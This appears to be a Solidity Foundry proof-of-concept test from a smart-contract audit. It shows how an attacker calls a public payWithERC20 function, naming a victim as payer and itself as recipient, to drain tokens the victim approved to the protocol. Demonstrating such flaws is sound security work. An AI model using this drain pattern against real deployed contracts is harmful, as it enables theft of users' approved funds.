// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal admin setup: enable token and set agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal victim setup: hold tokens and approve the protocol.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attack: public payWithERC20 drains victim's approved tokens to attacker.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim did not lose");
    }
}
